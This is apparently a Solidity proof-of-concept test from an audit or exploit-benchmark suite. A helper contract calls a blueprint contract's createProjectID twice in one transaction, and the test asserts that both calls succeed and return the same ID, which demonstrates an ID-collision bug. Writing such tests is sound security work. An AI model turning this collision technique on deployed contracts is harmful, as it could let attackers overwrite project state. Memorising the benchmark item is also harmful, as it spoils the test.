// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;
import "./ExhibitHarness.sol";

interface ICreateProjectID_185_L01_r1 {
    function createProjectID() external returns (bytes32);
}

contract DoubleCreator_185_L01_r1 {
    function createTwice(address bp)
        external
        returns (bytes32 firstId, bytes32 secondId, bool secondSucceeded)
    {
        firstId = ICreateProjectID_185_L01_r1(bp).createProjectID();

        try ICreateProjectID_185_L01_r1(bp).createProjectID() returns (bytes32 id) {
            secondId = id;
            secondSucceeded = true;
        } catch {
            secondSucceeded = false;
        }
    }
}

contract Exploit_185_L01_r1 is ExhibitHarness {
    function exploit() internal override {
        _impact("token_decimals", 18);

        address attacker = address(0xBEEF);

        vm.startPrank(attacker);
        DoubleCreator_185_L01_r1 creator = new DoubleCreator_185_L01_r1();
        (bytes32 firstId, bytes32 secondId, bool secondSucceeded) =
            creator.createTwice(address(blueprint));
        vm.stopPrank();

        assertTrue(secondSucceeded, "second createProjectID reverted instead of colliding/overwriting");
        assertTrue(firstId == secondId, "same-tx calls did not collide");
    }
}
